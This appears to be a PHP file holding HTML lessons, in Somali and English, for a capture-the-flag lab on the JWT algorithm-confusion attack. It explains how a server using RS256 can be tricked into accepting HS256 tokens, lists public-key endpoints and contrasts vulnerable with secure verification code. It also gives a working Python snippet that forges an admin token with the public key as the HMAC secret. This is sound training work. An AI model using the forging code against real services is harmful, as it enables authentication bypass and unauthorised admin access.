<?php
$__lessons = [];

$__lessons['lesson'] = <<<'HTMLEND'
<div class="ls">
<h3>🔄 Algorithm Confusion — RS256 → HS256</h3>
<p>Algorithm confusion (aka key confusion) waa advanced JWT attack. Server RS256 isticmaala — public key shared. Attacker wuxuu public key-ka isticmaalaa sidii HS256 secret! Server confused: RS256 public key HS256 secret ahaan verify gareey = attacker token-ka accepted!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Algorithm Confusion Flow</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Normal RS256 flow:
  Server:   sign with PRIVATE key
  Server:   verify with PUBLIC key
  
Algorithm Confusion Attack:
  Attacker: gets PUBLIC key (it's public!)
  Attacker: changes alg from RS256 → HS256
  Attacker: signs forged token with PUBLIC key (as HS256 secret)
  Server:   sees alg=HS256
  Server:   verifies with... PUBLIC key? (confused!)
  Server:   HMAC(header.payload, publicKey) == signature ✅
  Server:   ACCEPTS FORGED TOKEN! 💥</code></pre></div>
<div class="ls">
<h3>🔧 Attack Implementation</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Step by Step</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Step 1: Get RS256 public key
  (from /api/jwks.json or /.well-known/jwks.json)
  or derive from existing tokens

Step 2: Convert public key to PEM format
  -----BEGIN PUBLIC KEY-----
  MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKC...
  -----END PUBLIC KEY-----

Step 3: Forge HS256 token using PEM as secret
  jwt.encode(
    {"sub":"1","role":"admin"},
    public_key_pem,  ← use PUBLIC key as HS256 secret!
    algorithm="HS256"
  )

Step 4: Send token → Server accepts it!</code></pre></div>
<div class="ib ib-danger"><span class="ib-icon">🔴</span><div class="ib-body"><b>Real World:</b> PortSwigger research 2017 — algorithm confusion widespread. Many JWT libraries vulnerable. Fix: server-side algorithm whitelist!</div></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 7:</b> RS256 public key hel, HS256 ahaan sign garei, admin access hel!</div></div>
HTMLEND;

$__lessons[1] = <<<'HTMLEND'
<div class="ls"><h3>📚 Confusion Attack</h3>
<p>Algorithm confusion: server RS256 expects, laakiin HS256 token aqbalaa. Sababta: algorithm header-ka user-provided = server trusts it. Public key available = attacker uses as secret. Classic key confusion!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Confusion Logic</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Vulnerable verify code:
  alg = token.header["alg"]  // trust user's alg!
  
  if alg == "RS256":
      verify(token, publicKey)
  elif alg == "HS256":
      verify(token, publicKey)  // BUG! uses publicKey as HMAC secret
  
Secure code:
  EXPECTED_ALG = "RS256"  // hardcoded!
  if token.header["alg"] != EXPECTED_ALG:
      reject()  // reject different alg!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> rs256 to hs256 switch</div></div>
HTMLEND;

$__lessons[2] = <<<'HTMLEND'
<div class="ls"><h3>📚 Public Key as Secret</h3>
<p>RS256 public key waa public — anyone geli karaa /.well-known/jwks.json ama /api/public-key. Attacker wuxuu key-kaas HS256 secret ahaan isticmaalaa si uu token u sign gareeyo. Server "confused" = same key verify!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Get Public Key</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Common public key endpoints:
  /.well-known/jwks.json
  /api/jwks
  /api/v1/public-key
  /auth/public-key

JWKS response:
  {"keys":[{
    "kty":"RSA",
    "n":"syfFHfBN...",  ← modulus
    "e":"AQAB",         ← exponent
    "use":"sig",
    "kid":"key-1"
  }]}</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> as hs256 secret — symmetric confusion</div></div>
HTMLEND;

$__lessons[3] = <<<'HTMLEND'
<div class="ls"><h3>📚 Why Confusion Works</h3>
<p>Vulnerability waxay jirtaa marka server-ku: 1) user-provided algorithm trusts, 2) RS256 iyo HS256 xaaladaaba same key isticmaala. Library bug: verify() function algorithm-ka dynamically select garaa = attacker controls selection!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Vulnerable Libraries (historic)</span><button class="cb-copy">⧉ Copy</button></div><pre><code>java-jwt (Auth0) — older versions
PyJWT — before v2.4.0
node-jsonwebtoken — older versions

All had in common:
  jwt.verify(token, key)  
  // key used regardless of algorithm!
  
Now fixed with algorithm parameter required:
  jwt.verify(token, key, {algorithms: ['RS256']})</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> server uses public key to verify hs256</div></div>
HTMLEND;

$__lessons[4] = <<<'HTMLEND'
<div class="ls"><h3>📚 Attack Payload</h3>
<p>Lab 7: alg RS256 → HS256 bedel, public key-ka HS256 secret ahaan isticmaal, admin token forge garei!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Forge Confused Token</span><button class="cb-copy">⧉ Copy</button></div><pre><code>import jwt

public_key = open("public.pem").read()

# Change alg to HS256, sign with PUBLIC key!
token = jwt.encode(
    {"sub": "1", "role": "admin"},
    public_key,            # ← Public key as HS256 secret!
    algorithm="HS256"
)

# Header will show: {"alg":"HS256"}
# Server verifies with publicKey as HMAC secret
# Match! → Admin access!</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 7:</b> alg → HS256, public key as secret!</div></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> change alg to hs256</div></div>
HTMLEND;

$__lessons['flag'] = <<<'HTMLEND'
<div class="ls">
<h3>🚩 Lab 7 — Flag Hel</h3>
<p>Casharaka waa dhammaatay! Hadda lab-ka fur, payload geli, flag-ka copy garei.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Payload</span><button class="cb-copy">⧉ Copy</button></div><pre><code>alg: RS256 → HS256
public_key waa secret ahaan isticmaal
role: admin ku geli</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Tallaabada:</b> Lab 7 → alg confusion → public key as secret → admin token!</div></div>
HTMLEND;

return $__lessons;